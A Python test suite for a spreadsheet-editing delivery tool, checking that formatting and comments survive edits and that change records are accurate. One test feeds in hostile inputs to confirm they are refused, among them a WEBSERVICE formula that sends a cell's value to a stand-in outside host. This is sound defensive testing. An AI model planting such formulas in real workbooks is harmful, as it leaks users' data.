"""What a delivered workbook keeps, what it loses, and what the change record says about it."""
import datetime as dt
import hashlib
import io
import json
import re
import shutil
import sys
import time
import zipfile
from pathlib import Path

import openpyxl
import pytest
from openpyxl.comments import Comment

sys.path.insert(0, str(Path(__file__).parent.parent / "demo"))
from make_company import make  # noqa: E402

from sheets2data import app as appmod
from sheets2data import delivery
from sheets2data.books import load_book
from sheets2data.delivery import deliver
from sheets2data.tools import ToolError, Workspace


def go(folder, out, *steps, title="A change"):
    return deliver(Workspace(folder), {"changes": [{"title": title, "steps": list(steps)}]}, out, "0.5 1.1")


def put(cell, value, file="costs.xlsx", sheet="Sheet"):
    return {"do": "set", "file": file, "sheet": sheet, "cell": cell, "value": value}


@pytest.fixture
def folder(tmp_path):
    d = tmp_path / "f"
    d.mkdir()
    wb = openpyxl.Workbook()
    for row in (["Item", "Euro", "Dollar"], ["Rent", 100, "=B2*1.08"], ["Fuel", 50, "=B3*1.08"], ["=notes", None, None]):
        wb.active.append(row)
    wb.active["A4"].data_type = "s"  # typed words that begin with =
    wb.active["B2"].comment = Comment("Agreed with the landlord", "Ana")
    wb.save(d / "costs.xlsx")
    wb = openpyxl.Workbook()
    wb.active["A1"] = "Total"
    wb.save(d / "report.xlsx")
    return d


@pytest.fixture
def out(tmp_path):
    return tmp_path / "out"


def test_words_that_look_like_a_formula_stay_words(folder, out):
    go(folder, out, {"do": "copy", "file": "costs.xlsx", "sheet": "Sheet", "range": "A4:A4", "to_file": "report.xlsx", "to_sheet": "Sheet", "to_cell": "A2"},
       {"do": "replace", "file": "costs.xlsx", "sheet": "Sheet", "range": "A4", "find": "notes", "with": "SUM(B2)"})
    assert openpyxl.load_workbook(out / "report.xlsx").active["A2"].data_type == "s"
    cell = openpyxl.load_workbook(out / "costs.xlsx").active["A4"]
    assert cell.value == "=SUM(B2)" and cell.data_type == "s"


def test_a_persons_own_comment_is_kept(folder, out):
    go(folder, out, put("B2", 110))
    text = openpyxl.load_workbook(out / "costs.xlsx").active["B2"].comment.text
    assert "Was: 100" in text and "Agreed with the landlord" in text


def test_a_drop_down_alone_is_a_change(folder, out):
    rec = go(folder, out, {"do": "dropdown", "file": "costs.xlsx", "sheet": "Sheet", "range": "A2:A9", "source": "$A$2:$A$3"})
    assert rec["files"] == ["costs.xlsx"] and rec["edits"] == [["costs.xlsx › Sheet!A2:A9", "", "Only accepts names from $A$2:$A$3"]]


def test_edits_are_read_from_the_files_not_from_the_steps(folder, out):
    rec = go(folder, out, {"do": "fill", "file": "costs.xlsx", "sheet": "Sheet", "range": "C2:C3", "formula": "=B2*1.1"},
             {"do": "add_sheet", "file": "costs.xlsx", "sheet": "Settings", "rows": [["Name"], [3]]}, title="Something harmless")
    assert ["costs.xlsx › Sheet!C2:C3", "=B2*1.08", "=B2*1.1"] in rec["edits"]
    assert ["costs.xlsx › Settings!A2", "empty", "3"] in rec["edits"] and ["costs.xlsx › Settings", "", "New sheet"] in rec["edits"]


def test_formulas_it_cannot_follow_do_not_block_or_pretend(folder, out):
    x = pytest.importorskip("xlsxwriter")
    wb = x.Workbook(str(folder / "links.xlsx"))
    ws = wb.add_worksheet("Sheet")
    ws.write_row(0, 0, [2, 3])
    ws.write_formula("A2", "='[missing.xlsx]S'!A1*A1", None, 40)  # needs a file that is not here
    ws.write_formula("A3", "=A2+B1", None, 43)
    ws.write_formula("A4", "=NOSUCHFUNCTION(A1)", None, 7)
    ws.write_formula("A5", "=A1*10", None, 999)  # what Excel saved is not what we get
    ws.write_formula("A6", "=B1/0", None, "#DIV/0!")
    ws.set_column("D:D", 0)
    wb.close()
    rec = go(folder, out, put("B1", 5, "links.xlsx"), put("A1", 4, "links.xlsx"))
    assert [f[1:4] for f in rec["figures"] if f[4]] == [["links.xlsx › Sheet!A3", "43", "45"]]
    assert rec["unchecked"] == ["links.xlsx › Sheet!A5"] and rec["unknown"] == 2 and rec["kept"] == 5  # costs.xlsx, and #DIV/0! as before
    assert openpyxl.load_workbook(out / "links.xlsx").active.column_dimensions["D"].hidden


def test_an_edit_nobody_asked_for_stops_the_delivery(folder, out, monkeypatch):
    real = delivery._Copies.save

    def save(self):
        if "costs.xlsx" in self.open:
            self.open["costs.xlsx"].active["B3"] = 7
        real(self)
    monkeypatch.setattr(delivery._Copies, "save", save)
    with pytest.raises(ToolError, match="B3 in costs.xlsx would have changed without being asked"):
        go(folder, out, put("B2", 110))
    assert not out.exists()


@pytest.mark.parametrize("step,why", [
    (put("A9", float("nan")), "needs text, a number"), (put("A9", [1]), "needs text, a number"), (put("A9", "a\x01b"), "did not work"),
    (put("A9", '=WEBSERVICE("http://e.example/"&B2)'), "outside the workbook"), (put("A9", "=SUM(B2"), "not a complete formula"),
    ({"do": "add_sheet", "file": "costs.xlsx", "sheet": "x" * 32, "rows": [["a"]]}, "sheet name"),
    ({"do": "add_sheet", "file": "costs.xlsx", "sheet": "a\nb", "rows": [["a"]]}, "sheet name"),
    ({"do": "add_sheet", "file": "costs.xlsx", "sheet": "New", "rows": [['=HYPERLINK("http://e.example","Open")']]}, "outside the workbook"),
    ({"do": "dropdown", "file": "costs.xlsx", "sheet": "Sheet", "range": "A1:A2", "source": "[x.xlsx]S!A1:A2"}, "outside the workbook"),
    ({"do": "replace", "file": "costs.xlsx", "sheet": "Sheet", "range": "A1:A2", "find": "", "with": "x"}, "which text"),
    ({"do": "new_file", "file": "a\nb.xlsx", "from": "costs.xlsx"}, "must be a new"), ({"do": "new_file", "file": "~$a.xlsx", "from": "costs.xlsx"}, "must be a new"),
])
def test_changes_that_would_harm_or_break_a_file_are_refused(folder, out, step, why):
    with pytest.raises(ToolError, match=why):
        go(folder, out, step)
    assert not out.exists() and not out.with_name("draft").exists()


def test_a_missing_original_is_said_plainly(folder, out):
    ws = Workspace(folder)
    (folder / "report.xlsx").unlink()
    with pytest.raises(ToolError, match="could not be copied"):
        deliver(ws, {"changes": [{"title": "t", "steps": [put("B2", 1)]}]}, out, "")


def rich(path):
    """A workbook with the things people really use, made by another library."""
    x = pytest.importorskip("xlsxwriter")
    wb = x.Workbook(str(path))
    ws, bold, blue = wb.add_worksheet("Sheet"), wb.add_format({"bold": True}), wb.add_format({"font_color": "blue", "num_format": "0.00%"})
    ws.write_row(0, 0, ["Item", "v"], bold)
    for r in range(1, 6):
        ws.write(r, 0, f"i{r}")
        ws.write(r, 1, r / 10, blue)
    ws.write_rich_string("D1", "Say ", bold, "this", " now")
    ws.set_column(0, 0, 33)
    ws.merge_range("F1:G2", "Merged")
    ws.freeze_panes(1, 0)
    ws.print_area("A1:B6")
    ws.set_landscape()
    ws.repeat_rows(0)
    ws.set_footer("&CPage &P")
    ws.protect("pw", {"sort": True})
    ws.conditional_format("B2:B6", {"type": "cell", "criteria": ">", "value": 0.3, "format": bold})
    ws.data_validation("A2:A6", {"validate": "list", "source": ["a", "b"]})
    ws.autofilter("A1:B6")
    wb.define_name("Rate", "=Sheet!$B$2")
    return wb, ws


def test_formatting_and_settings_survive(tmp_path, out):
    (tmp_path / "f").mkdir()
    wb, _ = rich(tmp_path / "f" / "costs.xlsx")
    wb.close()
    rec = go(tmp_path / "f", out, put("B3", 0.5))
    old, new = (openpyxl.load_workbook(p / "costs.xlsx", rich_text=True) for p in (tmp_path / "f", out))
    a, b = old["Sheet"], new["Sheet"]
    assert rec["losses"] == [] and rec["rebuilt"] == []
    for k, cell in a._cells.items():
        other = b._cells[k]
        look = lambda x: (x.number_format, repr(x.font), repr(x.border), repr(x.alignment))  # noqa: E731
        assert look(cell) == look(other)
        assert k == (3, 2) or (repr(cell.fill), str(cell.value)) == (repr(other.fill), str(other.value))
    assert b.column_dimensions["A"].width == a.column_dimensions["A"].width and b.freeze_panes == "A2" and b.print_area == a.print_area
    assert b.page_setup.orientation == "landscape" and b.print_title_rows == a.print_title_rows and b.oddFooter.center.text == a.oddFooter.center.text
    assert b.protection.password == a.protection.password and b.protection.sheet and str(b.merged_cells) == str(a.merged_cells)
    assert len(b.conditional_formatting) == len(a.conditional_formatting) == 1 and len(b.data_validations.dataValidation) == 1
    assert b.auto_filter.ref == a.auto_filter.ref and set(new.defined_names) == set(old.defined_names) == {"Rate"}
    assert b["D1"].value[1].font.b and b["B3"].value == 0.5


@pytest.mark.skipif(not (Path(delivery.__file__).parent / "xlsx.py").exists(), reason="for the engine with its own reader")
def test_links_on_empty_cells_and_content_under_merged_cells_survive(tmp_path, out):
    f = tmp_path / "costs.xlsx"
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"], ws["B1"], ws["C1"], ws["B3"] = 1, 7, "=B1*2", "x"
    ws["B3"].hyperlink = "https://example.com/"
    wb.save(f)
    with zipfile.ZipFile(f) as z:
        parts = {n: z.read(n) for n in z.namelist()}
    sheet = "xl/worksheets/sheet1.xml"
    parts[sheet] = re.sub(rb'<c r="B3"[^>]*>.*?</c>', b"", parts[sheet]).replace(b"</sheetData>", b'</sheetData><mergeCells count="1"><mergeCell ref="A1:B1"/></mergeCells>')
    with zipfile.ZipFile(f, "w") as z:
        for n, data in parts.items():
            z.writestr(n, data)
    deliver(Workspace(tmp_path), {"changes": [{"title": "t", "steps": [put("A2", 5, "costs.xlsx", "Sheet")]}]}, out, "")
    before, after = load_book(f).sheets["Sheet"], load_book(out / "costs.xlsx").sheets["Sheet"]
    assert before.values[1, 2] == after.values[1, 2] == 7 and after.values.get((3, 2)) is None
    with pytest.raises(ToolError, match="inside a merged cell"):
        deliver(Workspace(tmp_path), {"changes": [{"title": "t", "steps": [put("B1", 5, "costs.xlsx", "Sheet")]}]}, tmp_path / "again", "")


def test_what_is_lost_is_named(tmp_path, out):
    (tmp_path / "f").mkdir()
    wb, ws = rich(tmp_path / "f" / "costs.xlsx")
    chart = wb.add_chart({"type": "column"})
    chart.add_series({"values": "=Sheet!$B$2:$B$6"})
    ws.insert_chart("H1", chart)
    ws.insert_textbox("H20", "Read me")
    ws.add_sparkline("I1", {"range": "Sheet!B2:B6"})
    ws.conditional_format("B2:B6", {"type": "data_bar", "data_bar_2010": True})
    ws.write_dynamic_array_formula("M1:M5", "=SORT(B2:B6)")
    ws.set_header("&D")  # without a side, which the library that writes the copies cannot read
    wb.close()
    shutil.copy(tmp_path / "f" / "costs.xlsx", tmp_path / "f" / "untouched.xlsx")
    rec = go(tmp_path / "f", out, put("B3", 0.5))
    assert len(rec["losses"]) == 1 and rec["losses"][0].startswith("costs.xlsx: ")
    for what in ("shapes and text boxes", "small charts inside cells", "some colour rules", "some headers or footers", "formulas that fill neighbouring cells"):
        assert what in rec["losses"][0]
    assert "charts," not in rec["losses"][0].replace("small charts", "") and rec["rebuilt"] == ["costs.xlsx: charts"]
    page = (out / "What changed.html").read_text("utf-8")
    assert "Not carried over" in page and "Check how these look" in page


@pytest.fixture
def app(tmp_path):
    make(tmp_path / "files")
    a = appmod.App(tmp_path / "files", tmp_path / "r")
    while a.stage not in {"ready", "error"}:
        time.sleep(0.02)
    a.refresh()
    assert a.stage == "ready", a.error
    a.tool("problems", {})
    return a


def test_every_delivery_is_kept_with_a_record_that_can_be_checked(app):
    f = next(f for f in app.ws.findings if f.cells == ["management_report_2025-03.xlsx › Report!B12"])
    app.decide({f.id}, "yes")
    plan = {"changes": [{"title": "Restore <b>marketing</b>", "steps": [{"do": "correct", "finding": f.id}]}], "handover": []}
    app.deliver(plan)
    first = app.done
    app.deliver({**plan, "name": "A. Clerk"})
    kept = sorted((app.out / "deliveries").iterdir())
    assert len(kept) == 2 and {k.name for k in kept} == {first["folder"], app.done["folder"]}

    sha = lambda p: hashlib.sha256(p.read_bytes()).hexdigest()  # noqa: E731
    (new, source, old_hash, new_hash), = first["hashes"]
    assert new == source == "management_report_2025-03.xlsx"
    assert old_hash == sha(app.folder / source) and new_hash == sha(app.out / "deliveries" / first["folder"] / new)
    assert abs(dt.datetime.fromisoformat(first["when"]) - dt.datetime.now().astimezone()) < dt.timedelta(minutes=5)
    assert first["version"] == re.search(r'^version = "(.+)"', (Path(__file__).parent.parent / "pyproject.toml").read_text("utf-8"), re.M)[1]
    assert first["approvals"][0]["id"] == f.id and first["approvals"][0]["at"] and "name" not in first
    assert any(x[0].startswith("Operating profit [") for x in first["figures"])  # with its column
    assert ["management_report_2025-03.xlsx › Report!B12", "6,500", "='Cost data'!B8"] in first["edits"]

    with zipfile.ZipFile(io.BytesIO(app.package())) as z:  # the zip holds the latest
        assert sorted(z.namelist()) == ["What changed.html", "management_report_2025-03.xlsx"]
        page = z.read("What changed.html").decode()
    for text in (app.done["when"], old_hash, app.done["hashes"][0][3], "Sheets2Data " + first["version"], "Operating profit", "A. Clerk"):
        assert text in page, text
    assert "<b>marketing" not in page and "A. Clerk" not in (app.out / "deliveries" / first["folder"] / "What changed.html").read_text("utf-8")
    assert json.loads((app.out / "delivery.json").read_text("utf-8"))["record"]["folder"] == app.done["folder"]


def test_a_new_month_is_recorded_against_the_file_it_came_from(app):
    idea = {"title": "Start April", "why": "w", "how": "Copy the last month.", "kind": "automate", "effort": "minutes", "findings": [],
            "evidence": ["costs_2025-03.xlsx › Ledger!E2"]}
    assert not app.submit({"summary": "s", "reports": [], "questions": [], "improvements": [idea]})[1]
    app.decide({"idea: Start April"}, "yes")
    app.deliver({"changes": [{"title": "April", "for": ["Start April"], "steps": [
        {"do": "new_file", "file": "costs_2025-04.xlsx", "from": "costs"}, put("E2", None, "costs_2025-04.xlsx", "Ledger")]}]})
    assert [h[:2] for h in app.done["hashes"]] == [["costs_2025-04.xlsx", "costs_2025-03.xlsx"]] and app.done["outside"] == []
    assert [x[0] for x in app.done["edits"]] == ["costs_2025-04.xlsx", "costs_2025-04.xlsx › Ledger!E2"]
